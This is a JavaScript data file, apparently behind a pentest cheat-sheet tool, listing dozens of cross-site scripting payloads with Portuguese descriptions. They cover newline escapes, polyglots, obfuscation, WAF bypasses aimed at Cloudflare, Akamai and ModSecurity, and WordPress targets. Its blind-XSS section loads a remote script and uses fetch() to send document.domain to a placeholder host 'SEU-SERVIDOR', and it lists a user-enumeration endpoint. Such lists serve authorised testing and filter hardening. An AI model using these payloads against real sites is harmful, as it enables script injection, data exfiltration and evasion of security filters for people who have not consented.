const PAYLOADS = [
  {
    category: "Quebra de Linha (%0A)",
    groups: [
      {
        title: "Escape via newline / CR / TAB — quebra de contexto HTML",
        items: [
          { code: "%0A<img src=x onerror=alert(1)>", desc: "newline antes da tag — foge de filtros por linha" },
          { code: "%0D%0A<svg/onload=alert(1)>", desc: "CRLF — quebra de header/HTML" },
          { code: "%09<img src=x onerror=alert(1)>", desc: "TAB (%09) como separador" },
          { code: '"%0Aonfocus=alert(1)%0Aautofocus="', desc: "quebra de atributo com newline + autofocus" },
          { code: "'%0Aonmouseover=alert(1)%0A'", desc: "atributo aspas simples + newline" },
          { code: "<svg%0Aonload=alert(1)>", desc: "newline dentro da tag, entre atributos" },
          { code: "<img%0Asrc=x%0Aonerror=alert(1)>", desc: "newline separando atributos" },
          { code: "<img%0Csrc=x%0Conerror=alert(1)>", desc: "form feed (%0C) — separador válido de atributos" },
          { code: "%0A=%22onfocus=alert(1)%22", desc: "newline para escapar de valor de atributo" },
          { code: "javascript:alert(1)%0A//", desc: "newline para comentar sufixo em URL javascript:" },
        ]
      }
    ]
  },
  {
    category: "Polyglots",
    groups: [
      {
        title: "Payloads multi-contexto de relatórios públicos",
        items: [
          { code: "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e", desc: "polyglot clássico (multi-contexto total)" },
          { code: "'\"--></style></script><svg onload=alert(1)>", desc: "quebra atributo + style + script de uma vez" },
          { code: "\"><svg/onload=alert(1)>//", desc: "fecha atributo e injeta SVG" },
          { code: "'-alert(1)-'", desc: "contexto JS — operador dentro de string" },
          { code: "</script><svg onload=alert(1)>", desc: "fecha script inline e injeta" },
          { code: "\">{{7*7}}${7*7}<%= 7*7 %>", desc: "detecção de template injection (SSTI)" },
        ]
      }
    ]
  },
  {
    category: "Eventos",
    groups: [
      {
        title: "Substituindo onclick / onload",
        items: [
          { code: '<a onmouseover="alert(1)">Hover me</a>', desc: "onmouseover — requer hover" },
          { code: '<input onfocus="alert(1)" autofocus>', desc: "onfocus + autofocus — sem interação" },
          { code: '<img src=x onerror=alert(1)>', desc: "onerror — clássico" },
          { code: '<video><source onerror=alert(1)>', desc: "onerror em <source>" },
          { code: '<details open ontoggle=alert(1)>', desc: "ontoggle — automático" },
          { code: '<marquee onstart=alert(1)>x</marquee>', desc: "onstart — automático" },
          { code: '<body onpageshow=alert(1)>', desc: "onpageshow — carregamento" },
          { code: '<input oninvalid=alert(1) required><input type=submit>', desc: "oninvalid — validação" },
        ]
      }
    ]
  },
  {
    category: "Funções",
    groups: [
      {
        title: "Substituindo alert()",
        items: [
          { code: '<img src=x onerror=prompt(1)>', desc: "prompt()" },
          { code: '<img src=x onerror=confirm(1)>', desc: "confirm()" },
          { code: '<img src=x onerror=print()>', desc: "print()" },
          { code: "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>", desc: "eval + Base64" },
          { code: "<img src=x onerror=setTimeout('alert(1)',1)>", desc: "setTimeout string" },
          { code: '<img src=x onerror=window["al"+"ert"](1)>', desc: "concatenação" },
          { code: '<img src=x onerror=alert`1`>', desc: "template literal" },
          { code: '<img src=x onerror=top[8680439..toString(30)](1)>', desc: "toString(30) ofuscação" },
        ]
      }
    ]
  },
  {
    category: "Tags",
    groups: [
      {
        title: "Substituindo <script>",
        items: [
          { code: '<svg onload=alert(1)>', desc: "SVG onload" },
          { code: '<svg/onload=alert(1)>', desc: "SVG com slash" },
          { code: '<iframe src="javascript:alert(1)"></iframe>', desc: "iframe javascript:" },
          { code: '<object data="javascript:alert(1)">', desc: "object data" },
          { code: '<embed src="javascript:alert(1)">', desc: "embed src" },
          { code: '<math><mtext><table><mglyph><svg><mtext><script>alert(1)</script>', desc: "mutation XSS" },
        ]
      }
    ]
  },
  {
    category: "Ofuscação",
    groups: [
      {
        title: "Encoding e sintaxe",
        items: [
          { code: '%253Cscript%253Ealert(1)%253C/script%253E', desc: "double URL encoding" },
          { code: '%3Cimg%20src=x%20onerror=alert(1)%3E', desc: "URL encoding simples" },
          { code: '<img src=x onerror=ale\\u0072t(1)>', desc: "unicode escape" },
          { code: '<IMG SRC=x OnErRoR=alert(1)>', desc: "case randomizado" },
          { code: '<img/src=x/onerror=alert(1)>', desc: "slash no lugar de espaço" },
          { code: '&#60;img src=x onerror=alert(1)&#62;', desc: "entidades numéricas" },
          { code: "<img src=x onerror=Function('ale'+'rt(1)')()>", desc: "Function constructor" },
          { code: '<img src=x onerror=location="javascript:alert(1)">', desc: "location redirect" },
        ]
      }
    ]
  },
  {
    category: "WAF Bypass Pro",
    groups: [
      {
        title: "Técnicas modernas contra WAFs (Cloudflare, Akamai, ModSecurity)",
        items: [
          { code: '<svg><animate onbegin=alert(1) attributeName=x dur=1s>', desc: "animate onbegin — raramente assinado" },
          { code: '<img src=x onerror=&#97;lert(1)>', desc: "entidade HTML dentro do handler — quebra regex de função" },
          { code: '<iframe srcdoc="&lt;img src=x onerror=alert(1)&gt;">', desc: "srcdoc — HTML dentro de atributo escapado" },
          { code: '<input type=image src=x onerror=alert(1)>', desc: "input type=image com src inválido" },
          { code: '<form><button formaction=javascript:alert(1)>x</button>', desc: "formaction javascript:" },
          { code: '<a href="javas&#99;ript:alert(1)">x</a>', desc: "entidade no scheme javascript:" },
          { code: '<xss style="display:block;animation-name:x" onanimationstart=alert(1)></xss><style>@keyframes x{}</style>', desc: "onanimationstart via CSS keyframes" },
          { code: '<img src=x onerror=globalThis[`al`+`ert`](1)>', desc: "template literal + concatenação" },
          { code: '<noscript><p title="</noscript><img src=x onerror=alert(1)>">', desc: "mutation XSS via noscript" },
          { code: '<math href="javascript:alert(1)"><blink>click</blink></math>', desc: "MathML namespace confusion" },
          { code: '<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>click</text></a>', desc: "SVG animate href javascript:" },
          { code: '<body onload=alert(1) onpageshow=alert(2) onfocus=alert(3)>', desc: "múltiplos handlers — WAF pode validar só o 1º" },
          { code: '<img src=`x`onerror=alert(1)>', desc: "backtick em atributo — parsers antigos" },
          { code: '<iframe/onload="this.src=\'javascript:alert(1)\'">', desc: "iframe auto-reescrita de src" },
        ]
      },
      {
        title: "Encoding profundo",
        items: [
          { code: '%2522%253E%253Csvg%2520onload%253Dalert(1)%253E', desc: "triple URL encoding" },
          { code: '<img src=x onerror="\\u0061lert(1)">', desc: "unicode escape dentro de handler" },
          { code: '<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>', desc: "fromCharCode — sem nenhuma letra do payload" },
          { code: '<svg onload="location=\'java\'+\'script:ale\'+\'rt(1)\'">', desc: "scheme quebrado em concatenação" },
        ]
      }
    ]
  },
  {
    category: "Stored / Blind XSS",
    groups: [
      {
        title: "Persistente e out-of-band",
        items: [
          { code: '<img src=x onerror=alert(document.domain)>', desc: "stored básico — prova de execução" },
          { code: '"><svg onload=alert(document.domain)>', desc: "stored com quebra de atributo" },
          { code: '<script src="https://SEU-SERVIDOR/x.js"></script>', desc: "blind XSS — callback externo (painel tipo XSS Hunter)" },
          { code: '<img src="https://SEU-SERVIDOR/ping">', desc: "blind XSS leve — pingback quando renderizar" },
          { code: '\'"><img src=x onerror="fetch(\'https://SEU-SERVIDOR/\'+document.domain)">', desc: "blind com exfil do domínio (use só em escopo!)" },
          { code: '<input onfocus=alert(document.domain) autofocus>', desc: "stored em campo — dispara ao admin visualizar" },
          { code: '<details open ontoggle=alert(document.domain)>', desc: "stored sem clique — ideal p/ painel admin" },
        ]
      }
    ]
  },
  {
    category: "WordPress",
    groups: [
      {
        title: "Testes específicos para alvos WP",
        items: [
          { code: '/?s="><svg/onload=alert(document.domain)>', desc: "busca nativa do WP — XSS refletido em temas mal codificados" },
          { code: '/?s=%22%3E%3Cimg%20src=x%20onerror=alert(document.domain)%3E', desc: "busca WP — versão URL-encoded" },
          { code: '<img src=x onerror=alert(document.domain)>', desc: "campo mensagem do Contact Form 7 — stored no wp-admin" },
          { code: '"><script>alert(document.domain)</script>', desc: "comentários de posts — testa escape do tema" },
          { code: '<a href="javascript:alert(document.domain)">clique</a>', desc: "comentários WP — muitos temas permitem <a>" },
          { code: '/wp-json/wp/v2/users', desc: "REST API — enumeração de usuários (recon, não XSS, mas vale no relatório)" },
          { code: '<svg/onload=alert(document.domain)>', desc: "campos de perfil (biografia, website) — stored clássico" },
          { code: '%0A%3Cimg%20src=x%20onerror=alert(document.domain)%3E', desc: "newline bypass em parâmetros de plugins" },
        ]
      }
    ]
  }
];
